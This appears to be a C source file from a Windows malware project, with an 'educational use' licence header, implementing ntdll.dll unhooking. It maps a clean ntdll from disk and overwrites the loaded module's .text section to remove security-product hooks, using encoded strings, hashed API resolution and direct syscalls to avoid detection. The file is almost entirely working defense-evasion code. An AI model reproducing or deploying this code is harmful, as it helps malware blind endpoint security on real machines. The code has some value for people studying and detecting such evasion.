/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "defense_unhook.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include "misery_config.h"
#include <string.h>


#define UH_OBJ_CASE_INSENSITIVE   0x00000040L
#define UH_FILE_READ_DATA          0x00000001
#define UH_FILE_READ_ATTRIB        0x00000080
#define UH_SYNCHRONIZE             0x00100000
#define UH_FILE_SHARE_READ         0x00000001
#define UH_FILE_SYNC_IO_NONALERT   0x00000020
#define UH_SEC_IMAGE               0x01000000
#define UH_SECTION_ALL_ACCESS      0x000F
#define UH_CURRENT_PROCESS         ((HANDLE)(LONG_PTR)-1)

#define UH_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))


typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UH_UNICODE_STRING;

typedef struct {
    ULONG              Length;
    HANDLE             RootDirectory;
    UH_UNICODE_STRING *ObjectName;
    ULONG              Attributes;
    PVOID              SecurityDescriptor;
    PVOID              SecurityQualityOfService;
} UH_OBJECT_ATTRIBUTES;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} UH_IO_STATUS_BLOCK;


typedef NTSTATUS (NTAPI *tNtOpenFile)(
    PHANDLE, ACCESS_MASK, PVOID, PVOID, ULONG, ULONG);

typedef NTSTATUS (NTAPI *tNtCreateSection)(
    PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);

typedef NTSTATUS (NTAPI *tNtMapViewOfSection)(
    HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T,
    PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);

typedef NTSTATUS (NTAPI *tNtUnmapViewOfSection)(HANDLE, PVOID);

typedef NTSTATUS (NTAPI *tNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);


#define UH_DOS_MAGIC  0x5A4D
#define UH_PE_MAGIC   0x00004550

/* SeDec-encoded ".text" */
static const BYTE uh_sec_text[] = { 0x89, 0x4F, 0xA7, 0x20, 0xD3 };

static bool UhFindTextSection(BYTE *base, DWORD *rva, DWORD *size) {
    if (*(WORD *)base != UH_DOS_MAGIC)
        return false;

    DWORD peOff = *(DWORD *)(base + 0x3C);
    if (*(DWORD *)(base + peOff) != UH_PE_MAGIC)
        return false;

    char secName[8];
    SeDec(secName, uh_sec_text, sizeof(uh_sec_text));

    WORD numSections = *(WORD *)(base + peOff + 6);
    WORD optSize     = *(WORD *)(base + peOff + 20);
    BYTE *secHdr     = base + peOff + 24 + optSize;

    for (WORD i = 0; i < numSections; i++, secHdr += 40) {
        if (memcmp(secHdr, secName, 5) == 0) {
            *rva  = *(DWORD *)(secHdr + 12);
            *size = *(DWORD *)(secHdr + 8);
            SecureZeroMemory(secName, sizeof(secName));
            return true;
        }
    }

    SecureZeroMemory(secName, sizeof(secName));
    return false;
}


/* SeDec-encoded "\\??\C:\Windows\System32\ntdll.dll" */
static const BYTE uh_ntdll_path[] = {
    0xFB, 0x04, 0xFD, 0x04, 0xE4, 0x01, 0x9E, 0x0F,
    0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0x9E, 0x0B,
    0xDE, 0x48, 0xB6, 0x3D, 0xCA, 0x08, 0xF0, 0x04,
    0xC9, 0x4F, 0xA6, 0x34, 0xCB, 0x15, 0xA6, 0x34,
    0xCB
};

bool DefenseUnhookNtdll(void) {
    if (!g_rslr_ntdll) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: resolver not initialized");
        return false;
    }

    tNtOpenFile             pOpen      = UH_PICK(H_FN_NTOPENFILE,             SyscNtOpenFile,             tNtOpenFile);
    tNtCreateSection        pCreateSec = UH_PICK(H_FN_NTCREATESECTION,        SyscNtCreateSection,        tNtCreateSection);
    tNtMapViewOfSection     pMapView   = UH_PICK(H_FN_NTMAPVIEWOFSECTION,     SyscNtMapViewOfSection,     tNtMapViewOfSection);
    tNtUnmapViewOfSection   pUnmap     = UH_PICK(H_FN_NTUNMAPVIEWOFSECTION,   SyscNtUnmapViewOfSection,   tNtUnmapViewOfSection);
    tNtProtectVirtualMemory pProtect   = UH_PICK(H_FN_NTPROTECTVIRTUALMEMORY, SyscNtProtectVirtualMemory, tNtProtectVirtualMemory);
    tNtClose                pClose     = UH_PICK(H_FN_NTCLOSE,                SyscNtClose,                tNtClose);

    if (!pOpen || !pCreateSec || !pMapView || !pUnmap || !pProtect || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: cannot resolve required Nt functions");
        return false;
    }

    bool    result    = false;
    HANDLE  hFile     = NULL;
    HANDLE  hSection  = NULL;
    PVOID   cleanBase = NULL;
    SIZE_T  viewSize  = 0;

    char narrowPath[64];
    SeDec(narrowPath, uh_ntdll_path, sizeof(uh_ntdll_path));

    WCHAR ntdllPath[64];
    for (int i = 0; i < (int)sizeof(uh_ntdll_path) && narrowPath[i]; i++)
        ntdllPath[i] = (WCHAR)narrowPath[i];
    ntdllPath[sizeof(uh_ntdll_path)] = 0;
    SecureZeroMemory(narrowPath, sizeof(narrowPath));

    UH_UNICODE_STRING uPath;
    uPath.Length        = (USHORT)(sizeof(uh_ntdll_path) * sizeof(WCHAR));
    uPath.MaximumLength = (USHORT)((sizeof(uh_ntdll_path) + 1) * sizeof(WCHAR));
    uPath.Buffer        = ntdllPath;

    UH_OBJECT_ATTRIBUTES oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length     = sizeof(oa);
    oa.ObjectName = &uPath;
    oa.Attributes = UH_OBJ_CASE_INSENSITIVE;

    UH_IO_STATUS_BLOCK iosb;
    memset(&iosb, 0, sizeof(iosb));

    NTSTATUS status = pOpen(
        &hFile,
        UH_FILE_READ_DATA | UH_FILE_READ_ATTRIB | UH_SYNCHRONIZE,
        &oa, &iosb,
        UH_FILE_SHARE_READ,
        UH_FILE_SYNC_IO_NONALERT);

    SecureZeroMemory(ntdllPath, sizeof(ntdllPath));

    if (status != 0 || !hFile) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtOpenFile failed (0x%08lX)", status);
        goto cleanup;
    }

    status = pCreateSec(
        &hSection, UH_SECTION_ALL_ACCESS,
        NULL, NULL,
        PAGE_READONLY, UH_SEC_IMAGE,
        hFile);

    if (status != 0 || !hSection) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtCreateSection failed (0x%08lX)", status);
        goto cleanup;
    }

    status = pMapView(
        hSection, UH_CURRENT_PROCESS,
        &cleanBase, 0, 0,
        NULL, &viewSize,
        1,  /* ViewShare */
        0,  /* AllocationType */
        PAGE_READONLY);

    if (status != 0 || !cleanBase) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtMapViewOfSection failed (0x%08lX)", status);
        goto cleanup;
    }

    DWORD loadedRva, loadedSize;
    if (!UhFindTextSection((BYTE *)g_rslr_ntdll, &loadedRva, &loadedSize)) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text not found in loaded module");
        goto cleanup;
    }

    DWORD cleanRva, cleanSize;
    if (!UhFindTextSection((BYTE *)cleanBase, &cleanRva, &cleanSize)) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text not found in clean module");
        goto cleanup;
    }

    if (loadedRva != cleanRva) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: .text RVA mismatch (0x%lX vs 0x%lX)",
                  loadedRva, cleanRva);
        goto cleanup;
    }

    DWORD copySize = (loadedSize < cleanSize) ? loadedSize : cleanSize;

    BYTE *loadedText = (BYTE *)g_rslr_ntdll + loadedRva;
    BYTE *cleanText  = (BYTE *)cleanBase    + cleanRva;

    PVOID  protBase = (PVOID)loadedText;
    SIZE_T protSize = copySize;
    ULONG  oldProt  = 0;

    status = pProtect(UH_CURRENT_PROCESS, &protBase, &protSize,
                      PAGE_EXECUTE_READWRITE, &oldProt);
    if (status != 0) {
        MiseryLog(MISERY_LOG_WARN, "Unhook: NtProtectVirtualMemory RWX failed (0x%08lX)", status);
        goto cleanup;
    }

    memcpy(loadedText, cleanText, copySize);

    pProtect(UH_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);

    MiseryLog(MISERY_LOG_INFO, "Unhook: restored %lu bytes at RVA 0x%lX", copySize, loadedRva);
    result = true;

cleanup:
    if (cleanBase) pUnmap(UH_CURRENT_PROCESS, cleanBase);
    if (hSection)  pClose(hSection);
    if (hFile)     pClose(hFile);
    return result;
}
